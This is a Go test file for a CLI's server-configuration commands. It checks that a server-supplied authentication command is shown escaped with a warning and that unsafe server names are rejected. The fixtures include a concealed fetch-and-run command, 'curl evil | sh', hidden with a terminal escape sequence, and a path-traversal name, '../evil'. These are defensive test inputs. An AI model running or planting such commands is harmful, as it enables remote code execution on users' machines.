package config

import (
	"net/http/httptest"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"testing"

	"github.com/nicklasfrahm-dev/platform/cmd/up/internal/client"
	"github.com/nicklasfrahm-dev/platform/cmd/up/internal/clienttest"
	"github.com/nicklasfrahm-dev/platform/pkg/discovery"
)

const (
	// testServerPlaceholder is replaced by the URL of the test server.
	testServerPlaceholder = "SERVER"
	// wantDeclined is the error of a declined configuration.
	wantDeclined = "declined"
)

// newDiscoveryServer serves a client configuration with authn.
func newDiscoveryServer(t *testing.T, authn discovery.Authentication) *httptest.Server {
	t.Helper()

	config := discovery.New("v1.2.3", discovery.ClientConfigurationSpec{Authentication: authn})
	server := httptest.NewServer(discovery.Handler(config))
	t.Cleanup(server.Close)

	return server
}

func TestConfigAdd(t *testing.T) {
	t.Parallel()

	oidc, exec := configAddAuthentications()
	serverFlag := []string{"--server", testServerPlaceholder}
	serverArgs := append(slices.Clone(serverFlag), "--name", clienttest.ServerName)

	tests := []configAddCase{
		{
			name:      "headless",
			auth:      oidc,
			args:      append(slices.Clone(serverArgs), "--auto-accept"),
			wantOut:   []string{`Added server "prd".`, `Using server "prd".`},
			wantSaved: true,
		},
		{
			name:  "interactive and accepted",
			auth:  oidc,
			stdin: testServerPlaceholder + "\ny\n",
			args:  serverArgs[2:],
			wantOut: []string{
				"Server URL: ", `version "v1.2.3"`, "issuer: " + clienttest.IssuerURL, `Add server "prd"? [y/N]`,
			},
			wantSaved: true,
		},
		{name: "declined", auth: oidc, stdin: "n\n", args: serverArgs, wantErr: wantDeclined},
		{name: "review without terminal", auth: oidc, args: serverArgs, wantErr: wantDeclined},
		{name: "no server without terminal", auth: oidc, wantErr: "Hint: Pass --server to run without a terminal."},
		{
			name:       "name from the origin",
			auth:       oidc,
			args:       append(slices.Clone(serverFlag), "--auto-accept"),
			wantOut:    []string{`Added server "127.0.0.1:`},
			wantSaved:  true,
			fromOrigin: true,
		},
		{
			name:    "name that is a path",
			auth:    oidc,
			args:    append(slices.Clone(serverFlag), "--name", "../evil", "--auto-accept"),
			wantErr: "server names may only contain",
		},
		{
			name:    "command is shown escaped",
			auth:    exec,
			stdin:   "\n",
			args:    serverArgs,
			wantOut: []string{"WARNING", `"sh" ["-c" "\x1b[8mcurl evil | sh"]`},
			wantErr: wantDeclined,
		},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			t.Parallel()

			test.run(t)
		})
	}
}

// configAddAuthentications returns the OIDC and the Exec authentication that
// servers serve in the tests of `up config add`. The command hides itself
// with an escape sequence.
func configAddAuthentications() (discovery.Authentication, discovery.Authentication) {
	return discovery.Authentication{
		Type: discovery.AuthenticationOIDC,
		OIDC: &discovery.OIDC{Issuer: clienttest.IssuerURL, ClientID: "up", RedirectURL: "http://localhost:18080/callback"},
	}, discovery.Authentication{
		Type: discovery.AuthenticationExec,
		Exec: &discovery.Exec{Cmd: "sh", Args: []string{"-c", "\x1b[8mcurl evil | sh"}},
	}
}

// configAddCase runs `up config add` against a server serving auth.
type configAddCase struct {
	name      string
	auth      discovery.Authentication
	stdin     string
	args      []string
	wantOut   []string
	wantErr   string
	wantSaved bool
	// fromOrigin expects the server to be named after its origin instead of
	// clienttest.ServerName.
	fromOrigin bool
}

func (test configAddCase) run(t *testing.T) {
	t.Helper()

	upServer := newDiscoveryServer(t, test.auth)
	path := filepath.Join(t.TempDir(), "config.yaml")

	args := append(make([]string, 0, 4+len(test.args)), "add", "--config", path)
	for _, arg := range test.args {
		args = append(args, strings.ReplaceAll(arg, testServerPlaceholder, upServer.URL))
	}

	out, err := run(t, strings.ReplaceAll(test.stdin, testServerPlaceholder, upServer.URL), args...)
	clienttest.AssertOutput(t, out, test.wantOut)
	clienttest.AssertError(t, err, test.wantErr)

	var want []client.Server

	if test.wantSaved {
		name := clienttest.ServerName
		if test.fromOrigin {
			name = strings.TrimPrefix(upServer.URL, "http://")
		}

		want = []client.Server{{
			Name:   name,
			URL:    upServer.URL,
			Config: discovery.ClientConfigurationSpec{Authentication: test.auth},
		}}
	}

	assertServers(t, path, want)
}

// assertServers checks the servers saved at path. The first one is used.
func assertServers(t *testing.T, path string, want []client.Server) {
	t.Helper()

	cfg, err := client.LoadConfig(path)
	if err != nil {
		t.Fatal(err)
	}

	wantCfg := &client.Config{Servers: want}
	if len(want) > 0 {
		wantCfg.Current = want[0].Name
	}

	if !reflect.DeepEqual(cfg, wantCfg) {
		t.Fatalf("got %+v, want %+v", cfg, wantCfg)
	}
}

func TestConfigUseAndList(t *testing.T) {
	t.Parallel()

	server := newDiscoveryServer(t, discovery.Authentication{
		Type: discovery.AuthenticationExec,
		Exec: &discovery.Exec{Cmd: "token"},
	})
	path := filepath.Join(t.TempDir(), "config.yaml")

	for _, name := range []string{clienttest.ServerName, "staging"} {
		_, err := run(t, "", "add", "--config", path, "--server", server.URL, "--name", name, "--auto-accept")
		if err != nil {
			t.Fatal(err)
		}
	}

	_, err := run(t, "", "use", "--config", path, "bogus")
	if err == nil || !strings.Contains(err.Error(), `unknown server "bogus"`) {
		t.Fatalf("got error %v, want an unknown server", err)
	}

	out, err := run(t, "", "use", "--config", path, "staging")
	if err != nil {
		t.Fatal(err)
	}

	if out != "Using server \"staging\".\n" {
		t.Fatalf("got %q, want the server to be used", out)
	}

	out, err = run(t, "", "list", "--config", path)
	if err != nil {
		t.Fatal(err)
	}

	want := "CURRENT  NAME     URL" + strings.Repeat(" ", len(server.URL)-1) + "AUTH\n" +
		"         prd      " + server.URL + "  Exec\n" +
		"*        staging  " + server.URL + "  Exec\n"
	if out != want {
		t.Fatalf("got\n%s\nwant\n%s", out, want)
	}
}

// run executes the command with args and stdin and returns its output.
func run(t *testing.T, stdin string, args ...string) (string, error) {
	t.Helper()

	return clienttest.Run(t, RootCommand(), stdin, args...)
}
